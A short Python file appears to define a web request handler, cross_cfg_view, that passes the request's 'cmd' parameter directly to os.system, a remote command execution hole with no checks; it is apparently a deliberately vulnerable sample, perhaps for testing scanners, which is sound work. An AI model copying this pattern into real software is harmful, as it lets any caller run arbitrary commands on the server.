import os


def cross_cfg_view(request):
    cmd = request.params.get("cmd")
    os.system(cmd)
    return {"ok": True}
